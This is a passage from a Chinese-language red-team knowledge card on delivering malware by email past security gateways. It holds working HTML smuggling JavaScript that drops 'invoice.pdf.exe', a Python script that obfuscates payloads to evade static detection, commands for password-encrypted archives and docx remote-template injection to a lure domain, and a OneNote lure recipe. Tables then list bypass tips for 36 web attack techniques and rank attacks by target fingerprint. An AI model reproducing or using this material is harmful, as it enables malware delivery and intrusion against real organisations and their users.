#### 36.3 OneNote（.one）

```text
1. 新建 OneNote 分区，插入一个"伪装成附件"的嵌入对象
2. 嵌入对象指向一个 .bat/.hta 的 file:// 或远程 URL
3. 页面正文写"双击查看发票"，诱导双击
4. .one 文件本身是 OLE 复合文档，网关多不解包
```

#### 36.4 HTML smuggling

```javascript
// 纯 HTML 附件，浏览器本地拼出可执行文件并触发下载，全程不经过网关的文件检测
<html><body><script>
const b64 = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAA...";   // PE 的 base64
const bin = atob(b64);
const buf = new Uint8Array(bin.length);
for (let i=0;i<bin.length;i++) buf[i] = bin.charCodeAt(i);
const blob = new Blob([buf], {type:'application/octet-stream'});
const a = document.createElement('a');
a.href = URL.createObjectURL(blob);
a.download = 'invoice.pdf.exe';
document.body.appendChild(a); a.click();
</script></body></html>
```

```bash
# 分片混淆：把 base64 拆成多段数组，规避静态串检测
python3 - <<'EOF'
import base64
data = open('payload.exe','rb').read()
b = base64.b64encode(data).decode()
chunks = [b[i:i+64] for i in range(0, len(b), 64)]
js = "const P=[" + ",".join(f'"{c}"' for c in chunks) + "];"
js += "const bin=atob(P.join(''));"
js += "const u=new Uint8Array(bin.length);for(let i=0;i<bin.length;i++)u[i]=bin.charCodeAt(i);"
js += "const a=document.createElement('a');a.href=URL.createObjectURL(new Blob([u]));a.download='x.pdf';a.click();"
open('smuggle.html','w').write("<html><body><script>"+js+"</script></body></html>")
EOF
```

#### 36.5 其它容器

```text
.msi / .msp         → 用 WiX 打包，CustomAction 里跑命令
.chm                → 老格式，多数网关不解析
.scr / .pif / .cpl  → 改扩展名 + 图标
.hta                → mshta 直接执行，可内嵌 VBScript
.vhd / .vhdx        → 与 ISO 同思路
.7z / .rar 加密     → 密码在正文里，网关解不了
.docx 带 OLE        → 远程模板注入（.docx 里 settings.xml 指远程 template）
```

```bash
# 7z 加密（网关解不开）
7z a -p"invoice2024" -mhe=on invoice.7z payload.exe
# docx 远程模板注入
mkdir -p x/word/_rels && cp template.docx x/ && cd x
cat > word/_rels/settings.xml.rels <<'EOF'
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"
 Target="https://t.target-lure.tld/t.dotm" TargetMode="External"/>
</Relationships>
EOF
zip -r ../invoice.docx .
```

**成功标志**：`genisoimage` 产出的 ISO 能挂载且 `invoice.lnk` 图标正常；浏览器下载的 `smuggle.html` 落地文件哈希与源 PE 一致；7z 用密码能解出 payload。

**日志特征**（防守视角）：邮件附件是 `.iso`/`.img`/`.lnk`/`.one`/`.htm`；HTML 里有 `atob` + `Blob` + `download`；Office 文档的 `settings.xml.rels` 指向外部域；加密压缩包的密码出现在邮件正文。

---

## 九、检测对照总表

**原理**：一行一个手法，给"最省事的日志判据 + WAF 拦截情况 + 绕过要点"。WAF 一列写"能"表示有现成规则且默认开着，写"部分"表示要定制，写"否"表示规则层面拦不住。

| # | 手法 | 服务端日志特征 | WAF 能否拦 | 绕过要点 |
| --- | --- | --- | --- | --- |
| 1 | CL.TE 走私 | 单 TCP 连接双请求行；CL 与 body 长度不符；TE+CL 同现 | 部分（需 L7 重组） | chunk 十六进制大写、chunk 扩展、单字节 LF |
| 2 | TE.CL 走私 | 400 + body 含残留方法名；连接内 Host 变化 | 部分 | CL 前导 0、TE 前加空格 |
| 3 | TE.TE 双头 | 同一请求两个 `Transfer-Encoding` | 部分 | `Transfer-Encoding :`、`xchunked` |
| 4 | H2.CL / H2.TE | 边缘 h2 日志与源站 h1 日志 body 长度不一致 | 否 | `content-length: 0, 0`、trailers 放长度 |
| 5 | 走私利用 | 源站日志出现拼接路径、`GET` 带 body | 否 | 见 1–4 |
| 6 | 缓存投毒 | 回源量骤降；边缘日志含 `X-Forwarded-Host: 外部域` | 部分 | 用 `X-Original-URL`/`X-Forwarded-Scheme`、payload 拆两头 |
| 7 | 缓存欺骗 | 动态路径命中 `HIT`；路径含 `;`/`%00`/`%2f` | 部分 | `.avif`/`.map` 后缀、`%253b` 双编码 |
| 8 | 投毒+XSS | 首页响应哈希长期不变；`Location` 指外部域 | 部分 | 用 301 缓存而非 200；payload 进 canonical |
| 9 | CDN key 差异 | 同一资源不同 Host 共享 `Age` | 否 | 按厂商剥参规则选 payload 位置 |
| 10 | 服务端原型链 | body 含 `__proto__`/`constructor`/`prototype` | 部分 | `constructor.prototype`、数组下标、Unicode 变体 |
| 11 | 原型链 RCE | JSON 含 `NODE_OPTIONS`/`outputFunctionName`；node 派生 `sh -c` | 部分 | `global.process` 拼接、`'ex'+'ecSync'` |
| 12 | 客户端原型链 | URL 含 `__proto__`；CSP 报告 `script-src` 违规 | 部分 | hash 段不入 WAF、`#__proto__[x]=` |
| 13 | 原型链检测 | 状态码 510、JSON 缩进变化、多出 `X-Pwned` 头 | 否 | 换探针（status/json spaces/exposedHeaders） |
| 14 | 单包竞态 | 同 session 毫秒级 N 请求；`INSERT` 同事务窗口重复 | 否 | 每请求换 `X-Request-Id` |
| 15 | 券/提现竞态 | 同 `coupon_code` 多次 `redeem` 成功 | 否 | 加随机 header 破去重 |
| 16 | Race-The-Web | 与 14/15 同 | 否 | 用 `-lb` 模式 |
| 17 | TOCTOU 配额 | 413 与 200 混杂；配额键并发自增 | 否 | chunked 上传、multipart 边界随机 |
| 18 | 越权三型 | 同一 token 顺序遍历 id；403/200 交替 | 部分 | `/Admin`、`;.json`、`X-Original-URL` |
| 19 | IDOR 12 变体 | `OPTIONS`/`HEAD` 高频；GraphQL 单请求多别名 | 部分 | 参数污染 `id=2&id=1`、版本降级 |
| 20 | 支付逻辑 | 状态非相邻跳变；`amount` 为负/极小；重复退款 | 部分 | 字符串金额、JSON 重复键、XML 形态 |
| 21 | 券叠加/跨账号 | 一单多 `discount`；券在未领取账号使用 | 否 | 重复键、`code` 数组、`\u0000` 分隔 |
| 22 | 多租户逃逸 | `tenant` 值随请求变化；`Host` 与会话租户不符 | 部分 | `X-Tenant` 尾空格、大小写变体 |
| 23 | JWT 六攻击 | `alg:none`、`kid` 含 `../`、`jku` 指外部域 | 部分 | 放 Cookie、`jku` 加 `#`、加无关 claim |
| 24 | OAuth 绕过 | `redirect_uri` 指外部域；同 `code` 两次换 token | 部分 | `%252f` 双编码、`#` 截断、IDN 同形 |
| 25 | SAML XSW | 解码后多 `<Assertion>`、`ID` 重复、签名不在首个 | 部分 | XSW1~XSW8 逐个试、Comment 截断 |
| 26 | 会话固定 | 登录前后 session id 相同；同 id 双 IP | 部分 | `;jsessionid=`、子域覆写 cookie |
| 27 | 2FA 绕过 | `/login` 后无 `/verify`；OTP 尝试上百次 | 部分 | 篡改响应、`mfa=true` 塞请求 |
| 28 | 密码重置链 | `/forgot` 带 `X-Forwarded-Host`；同 token 两次 `/reset` | 部分 | 双 `X-Forwarded-Host`、`X-Forwarded-Port` |
| 29 | Exchange | `X-BEResource`/`X-Rps-CAT`；`/owa/auth/*.aspx` 新增 | 部分 | `/autodiscover/autodiscover.json?@` 混淆 |
| 30 | VPN 边界 | 路径含 `..;/`、`/vpn/../`、`lang=/../` | 部分 | 原始路径不规范化、`+CSCOE+` 编码 |
| 31 | LB/反代 | LB 与源站路径不一致；`X-Forwarded-For` 多值 | 部分 | `--path-as-is`、`X-Forwarded-Proto` |
| 32 | Ingress 规范化 | 网关与后端路径不符；`//`、`%2e` | 部分 | rewrite-target 捕获组、`%61` 编码 |
| 33 | 钓鱼基础设施 | 新域名 + 全齐 SPF/DKIM/DMARC + 低龄 PTR | 部分 | 预热节奏、MAIL FROM 对齐 |
| 34 | 水坑供应链 | 页面引非白名单 JS；JS 哈希变化 URL 不变 | 否 | SRI 缺失、过期域、bucket 抢占 |
| 35 | 二维码/短信 | 短链域证书 <7 天；移动 UA 无 Referer | 部分 | 图像绕过 URL 提取、UA 分流 |
| 36 | 附件免杀 | `.iso`/`.lnk`/`.one`/`.htm` 附件；`atob`+`Blob` | 部分 | 加密 7z、远程模板、ISO 内 lnk |

---

## 十、目标指纹 → 优先手法

**用法**：扫描/指纹阶段拿到下表任一特征，直接跳该行三个手法，按列顺序试。左列越靠前，投入产出比越高。

| 目标指纹 | 优先 1 | 优先 2 | 优先 3 |
| --- | --- | --- | --- |
| 响应头 `Server: nginx` + `X-Cache: HIT` + Age 存在 | 缓存投毒（6） | 缓存欺骗（7） | 走私 CL.TE（1） |
| 响应头 `cf-cache-status` / `cf-ray` | 缓存投毒 XFH（6） | 投毒+XSS（8） | 走私 TE.TE（3） |
| 响应头 `X-Served-By` / `Fastly-Debug` 可用 | 缓存欺骗后缀（7） | 缓存投毒 cookie（6） | 走私 H2.CL（4） |
| 响应头 `X-Akamai-*` / `akamai-x-get-cache-key` 有回显 | 缓存投毒剥参（6） | 缓存欺骗（7） | 越权 IDOR（18） |
| LB 前置 + 应用用 `X-Forwarded-For` 做 ACL | 走私绕 ACL（3） | 反代信任链（31） | 密码重置 Host 注入（28） |
| 响应头 `X-Powered-By: Express` | 服务端原型链（10） | 原型链 RCE（11） | 竞态提现（15） |
| 响应体 JSON 有缩进且 `X-Powered-By: Express` | 原型链 `json spaces`（13） | 原型链 RCE（11） | 越权 IDOR（19） |
| 前端 bundle 里有 `lodash.merge` / `qs` / `jquery-deparam` | 客户端原型链（12） | 服务端原型链（10） | 缓存投毒 XSS（8） |
| 登录/下单接口 + 有余额或库存概念 | 单包竞态（14） | 券重复核销（15） | 支付金额篡改（20） |
| 有优惠券/邀请/积分 | 券并发（21） | 邀请自邀（21） | TOCTOU 配额（17） |
| `Authorization: Bearer eyJ...` | JWT alg:none（23） | JWT 弱密钥（23） | JWT kid 注入（23） |
| 有 `/oauth/authorize` 或 `/connect/authorize` | redirect_uri 绕过（24） | state 缺失（24） | PKCE 降级（24） |
| 有 `/saml/` `/SAML/SSO` 或 `SAMLResponse` 参数 | XSW（25） | Comment 截断（25） | 断言重放（25） |
| 响应头 `X-OWA-Version` / 路径 `/owa/` `/ecp/` | ProxyShell（29） | ProxyLogon（29） | autodiscover 枚举（29） |
| 路径 `/+CSCOE+/` `/dana-na/` `/remote/fgt_lang` `/tmui/` | 边界 CVE 指纹（30） | X-Forwarded-Proto 绕 ACL（31） | 走私（1） |
| 路径 `//api/` 与 `/api/` 行为不同 | Ingress 规范化（32） | 反代 ACL（31） | 越权（18） |
| 多租户：URL 里 `/{tenant}/` 或 `X-Tenant-ID` | 多租户逃逸（22） | 上下文越权（18） | 客户端原型链（12） |
| 有 GraphQL `/graphql` 且 introspection 开 | GraphQL 别名批量（19） | IDOR 嵌套（19） | 越权导出（19） |
| 有文件导出/报表接口 | IDOR 导出（19） | 限额绕过（17） | 越权（18） |
| 有 `/metrics` `/internal` `/actuator` 可达 | 越权（18） | 走私绕 ACL（3） | 反代路径穿越（31） |
| 附件上传 + 配额 + 审批 | TOCTOU（17） | 越权审批（18） | 竞态（15） |
| 有密码重置 + 邮件外发 | Host 注入（28） | token 可预测（28） | 2FA 绕过（27） |
| 有 2FA/OTP 且无限速 | OTP 爆破（27） | OTP 竞态（27） | 响应篡改（27） |
| 登录后 session id 不换 | 会话固定（26） | 子域 cookie 覆写（26） | CSRF 配合（26） |
| 目标行业有协会/招标/统计站被员工高频访问 | 水坑供应链（34） | 钓鱼基础设施（33） | 二维码投递（35） |
| 邮件网关拦 exe 但不解包容器 | ISO/LNK（36） | HTML smuggling（36） | 加密 7z（36） |

---

**卡内交叉引用**

- 注入类原语（SQLi/XSS/上传/反序列化/SSRF）→ 旧卡，本卡只引不用
- 漏洞利用后的横向与持久 → `domains/post-exp-ops/credential-lateral`、`persistence`
- C2 与隐蔽通道 → `domains/post-exp-ops/c2-covert`
- 产品 CVE 细节 → `product-cve-packs` 技能（HTTP2 / Keycloak / n8n / Metabase 等）
- 索引总表 → `~/.dsh/tgsec-kb/INDEX.md`
